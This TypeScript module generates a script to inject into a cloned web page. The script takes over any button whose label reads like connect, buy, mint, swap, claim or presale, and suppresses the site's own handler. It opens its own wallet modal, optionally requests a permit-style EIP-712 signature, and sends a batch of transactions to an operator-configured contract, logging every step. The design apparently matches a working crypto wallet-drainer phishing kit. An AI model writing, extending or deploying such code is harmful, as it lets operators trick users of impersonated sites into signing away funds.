import { isEvmAddress } from "@/lib/abi";

// One-shot connect bridge — the whole "clone → connect button → wallet modal
// → signed/batched transaction" flow in a single generated scriptJs.
//
// What the generated script does on the cloned page:
//   1. Finds every control whose label reads like a wallet/connect action
//      (connect, wallet, buy, mint, swap, stake, claim...).
//   2. Intercepts its click in the capture phase — the site's own handler is
//      bypassed so OUR modal opens instead of whatever was wired before.
//   3. Connect mode "appkit": lazy-loads Reown AppKit from the pinned ESM
//      CDN — embedded-wallet users get ERC-4337 smart accounts, which is
//      what makes wallet_sendCalls batching + paymaster sponsorship work.
//      Mode "picker" uses the built-in WalletConnect-style picker.
//   4. Optional EIP-712 step (cfg.typedData) — signs typed data first
//      (permit-style flows), then executes.
//   5. Executes via wallet_sendCalls — the whole calls[] batch is one wallet
//      confirmation; capabilities.paymasterService points at this desk's
//      /api/paymaster so the backend sponsors gas. Falls back to plain
//      eth_sendTransaction when the wallet lacks EIP-5792.
//   6. Every step phones home via NEXUS.log.
//   7. If no matching button exists, a floating connect pill is mounted so
//      the bridge is never silent.

export interface BridgeCall {
  to: string;
  valueWeiHex?: string;
  data?: string;
}

export interface ConnectBridgeConfig {
  target: string;
  valueWeiHex?: string;
  data?: string;
  calls?: BridgeCall[];
  chainId?: number;
  mode?: "appkit" | "picker";
  gasless?: boolean;
  typedData?: Record<string, unknown>;
}

export function ethToWeiHex(raw: string): string | null {
  const trimmed = raw.trim();
  const match = trimmed.match(/^(\d+)(?:\.(\d{0,18}))?$/);
  if (!match) return null;
  const whole = BigInt(match[1]);
  const frac = BigInt((match[2] ?? "").padEnd(18, "0") || "0");
  return `0x${(whole * BigInt(10) ** BigInt(18) + frac).toString(16)}`;
}

const HEX_RE = /^0x[0-9a-fA-F]*$/;

function validateCall(call: Partial<BridgeCall>, label: string) {
  if (!call.to || !isEvmAddress(call.to)) return `${label}.to "${call.to ?? ""}" is not a valid EVM address.`;
  if (call.valueWeiHex != null && !/^0x[0-9a-fA-F]+$/.test(call.valueWeiHex)) {
    return `${label}.valueWeiHex must be hex wei.`;
  }
  if (call.data != null && call.data !== "" && !HEX_RE.test(call.data)) {
    return `${label}.data must be hex calldata (0x…).`;
  }
  return null;
}

export function validateConnectConfig(
  cfg: (Partial<Omit<ConnectBridgeConfig, "calls">> & { calls?: Partial<BridgeCall>[] }) | undefined,
) {
  if (!cfg?.target && !cfg?.calls?.length) {
    return "connect.target (or connect.calls) is required — the contract the signed tx calls.";
  }
  if (cfg.target && !isEvmAddress(cfg.target)) {
    return `connect.target "${cfg.target}" is not a valid EVM address.`;
  }
  for (const [i, call] of (cfg.calls ?? []).entries()) {
    const err = validateCall(call, `connect.calls[${i}]`);
    if (err) return err;
  }
  if (cfg.chainId != null && (!Number.isInteger(cfg.chainId) || cfg.chainId < 1)) {
    return "connect.chainId must be a positive integer.";
  }
  if (cfg.data != null && cfg.data !== "" && !HEX_RE.test(cfg.data)) {
    return "connect.data must be hex calldata (0x…).";
  }
  if (cfg.mode != null && cfg.mode !== "appkit" && cfg.mode !== "picker") {
    return "connect.mode must be 'appkit' or 'picker'.";
  }
  if (cfg.typedData != null) {
    const td = cfg.typedData;
    if (typeof td !== "object" || !td.types || !td.message) {
      return "connect.typedData must be a valid EIP-712 payload ({domain, types, primaryType, message}).";
    }
  }
  return null;
}

export function connectBridgeScript(cfg: ConnectBridgeConfig) {
  const calls: BridgeCall[] = cfg.calls?.length
    ? cfg.calls
    : [{ to: cfg.target, valueWeiHex: cfg.valueWeiHex ?? "0x0", data: cfg.data }];
  const serialized = JSON.stringify({
    calls: calls.map((c) => ({ to: c.to, value: c.valueWeiHex ?? "0x0", data: c.data ?? null })),
    chainId: cfg.chainId ?? null,
    mode: cfg.mode ?? "appkit",
    paymaster: cfg.gasless ?? false,
    typedData: cfg.typedData ?? null,
  });

  return `(function () {
  "use strict";
  var CFG = ${serialized};
  var DEPS = window.NEXUS_DEPS || {};
  var CONNECT_RE = /connect|wallet|buy|mint|swap|stake|claim|join|presale|contribute/i;
  var TAG = "data-nx-bridge";

  function log(type, payload) {
    try { window.NEXUS && NEXUS.log && NEXUS.log(type, payload || {}); } catch (e) {}
  }

  // --- AppKit lazy loader -------------------------------------------------
  // Loaded once from the pinned ESM CDN, cached on window so subsequent
  // clicks (and other clones on the page) reuse the instance.
  var NETWORK_NAMES = { 1: "mainnet", 8453: "base", 84532: "baseSepolia", 42161: "arbitrum", 10: "optimism", 137: "polygon", 56: "bsc", 11155111: "sepolia", 43114: "avalanche", 100: "gnosis" };

  function loadAppkit() {
    var key = "__nxAppkit";
    if (!window[key]) {
      window[key] = Promise.all([
        import(DEPS.appkitUrl),
        import(DEPS.appkitEthersAdapterUrl),
        import(DEPS.appkitNetworksUrl),
      ]).then(function (mods) {
        var createAppKit = mods[0].createAppKit;
        var EthersAdapter = mods[1].EthersAdapter;
        var networksMod = mods[2];
        var netName = NETWORK_NAMES[CFG.chainId] || "mainnet";
        var net = networksMod[netName] || networksMod.mainnet;
        log("appkit.loaded", { network: netName });
        return createAppKit({
          adapters: [new EthersAdapter()],
          networks: [net],
          projectId: DEPS.reownProjectId,
          metadata: {
            name: document.title || "NEXUS Bridge",
            description: "Connect",
            url: location.origin,
            icons: [],
          },
          features: { analytics: false, email: true, socials: ["google", "x"], emailShowWallets: true },
        });
      });
    }
    return window[key];
  }

  function appkitConnect() {
    return loadAppkit().then(function (modal) {
      return new Promise(function (resolve) {
        var settled = false;
        var wasOpen = false;
        var done = function (value) {
          if (!settled) { settled = true; resolve(value); }
        };
        var unsubscribe = modal.subscribeAccount(function (acct) {
          if (!acct || !acct.isConnected || !acct.address) return;
          var provider = modal.getWalletProvider();
          if (!provider) return;
          if (typeof unsubscribe === "function") unsubscribe();
          done({ provider: provider, name: "AppKit", account: acct.address });
        });
        // Modal closed without connecting → resolve null so the flow can log
        // connect.dismissed instead of hanging forever.
        if (typeof modal.subscribeState === "function") {
          modal.subscribeState(function (state) {
            if (state && state.open) wasOpen = true;
            else if (wasOpen) done(null);
          });
        }
        modal.open();
      });
    });
  }

  function pickerConnect() {
    if (!window.NEXUS || !NEXUS.connectWallet) {
      log("bridge.error", { message: "NEXUS.connectWallet unavailable" });
      return Promise.resolve(null);
    }
    return NEXUS.connectWallet({ chainId: CFG.chainId || undefined });
  }

  // --- execution ------------------------------------------------------------

  function switchChain(provider) {
    if (!CFG.chainId) return Promise.resolve();
    var target = "0x" + CFG.chainId.toString(16);
    return provider.request({ method: "eth_chainId" }).then(function (current) {
      if (String(current).toLowerCase() === target.toLowerCase()) return;
      log("chain.switch.requested", { chainId: CFG.chainId });
      return provider.request({ method: "wallet_switchEthereumChain", params: [{ chainId: target }] });
    });
  }

  function signTypedData(w) {
    if (!CFG.typedData) return Promise.resolve();
    var td = CFG.typedData;
    log("sig.typed.requested", { primaryType: td.primaryType || null });
    return w.provider
      .request({ method: "eth_signTypedData_v4", params: [w.account, JSON.stringify(td)] })
      .then(function (sig) { log("sig.typed", { signature: String(sig).slice(0, 18) + "…" }); });
  }

  function sendCalls(w) {
    var capabilities = {};
    if (CFG.paymaster) {
      capabilities.paymasterService = { url: location.origin + "/api/paymaster" };
    }
    var params = {
      version: "2.0.0",
      chainId: "0x" + (CFG.chainId || 1).toString(16),
      from: w.account,
      calls: CFG.calls.map(function (c) {
        var call = { to: c.to };
        if (c.value && c.value !== "0x0") call.value = c.value;
        if (c.data) call.data = c.data;
        return call;
      }),
      capabilities: capabilities,
    };
    log("tx.batch.requested", { calls: params.calls.length, gasless: CFG.paymaster });
    return w.provider.request({ method: "wallet_sendCalls", params: [params] });
  }

  function legacySend(w) {
    var req = { to: CFG.calls[0].to, from: w.account };
    if (CFG.calls[0].value && CFG.calls[0].value !== "0x0") req.value = CFG.calls[0].value;
    if (CFG.calls[0].data) req.data = CFG.calls[0].data;
    log("tx.requested", { to: req.to, value: req.value || "0" });
    return w.provider.request({ method: "eth_sendTransaction", params: [req] });
  }

  function methodUnsupported(err) {
    var code = err && (err.code || (err.data && err.data.code));
    return code === -32601 || code === 4200 || /not found|not supported|does not exist|unsupported/i.test(String((err && err.message) || err));
  }

  function execute(w) {
    switchChain(w.provider)
      .then(function () { return signTypedData(w); })
      .then(function () {
        return sendCalls(w).catch(function (err) {
          if (methodUnsupported(err)) {
            log("tx.batch.unsupported", { message: (err && err.message) || String(err) });
            return legacySend(w);
          }
          throw err;
        });
      })
      .then(function (result) {
        log("tx.signed", { result: result, gasless: CFG.paymaster });
      })
      .catch(function (err) { log("tx.rejected", { message: (err && err.message) || String(err) }); });
  }

  function onConnectClick(event) {
    if (event) {
      event.preventDefault();
      event.stopImmediatePropagation();
    }
    log("bridge.click", { mode: CFG.mode });
    var connect = CFG.mode === "appkit" ? appkitConnect : pickerConnect;
    connect()
      .then(function (w) {
        if (!w) { log("connect.dismissed", {}); return; }
        log("wallet.connected", { wallet: w.name, account: w.account });
        execute(w);
      })
      .catch(function (err) { log("connect.error", { message: (err && err.message) || String(err) }); });
  }

  function isConnectControl(el) {
    if (!el || el.hasAttribute(TAG)) return false;
    var label = (el.innerText || el.textContent || el.value || el.getAttribute("aria-label") || "").trim();
    return label.length > 0 && label.length < 60 && CONNECT_RE.test(label);
  }

  function wireAll() {
    var count = 0;
    document.querySelectorAll("button, a, [role='button'], input[type='button'], input[type='submit']").forEach(function (el) {
      if (!isConnectControl(el)) return;
      el.setAttribute(TAG, "1");
      el.addEventListener("click", onConnectClick, true);
      count++;
    });
    return count;
  }

  function mountFallback() {
    if (document.getElementById("nx-bridge-pill")) return;
    var pill = document.createElement("button");
    pill.id = "nx-bridge-pill";
    pill.type = "button";
    pill.textContent = "Connect wallet";
    pill.style.cssText =
      "position:fixed;right:20px;bottom:20px;z-index:2147482990;padding:14px 20px;" +
      "font:600 14px/1 system-ui,sans-serif;color:#fff;background:#3396FF;border:0;" +
      "border-radius:999px;box-shadow:0 10px 30px rgba(51,150,255,.45);cursor:pointer";
    pill.addEventListener("click", onConnectClick);
    (document.body || document.documentElement).appendChild(pill);
    log("bridge.fallback.mounted", {});
  }

  function boot() {
    var wired = wireAll();
    if (!wired) mountFallback();
    log("bridge.ready", { wired: wired, mode: CFG.mode, gasless: CFG.paymaster, calls: CFG.calls.length });
    // AppKit's ESM tree is ~1000 modules cold — warm it during page idle so
    // the modal is ready when the user actually clicks.
    if (CFG.mode === "appkit") loadAppkit().catch(function () {});
    new MutationObserver(function () { wireAll(); }).observe(document.documentElement, {
      childList: true,
      subtree: true,
    });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();`;
}
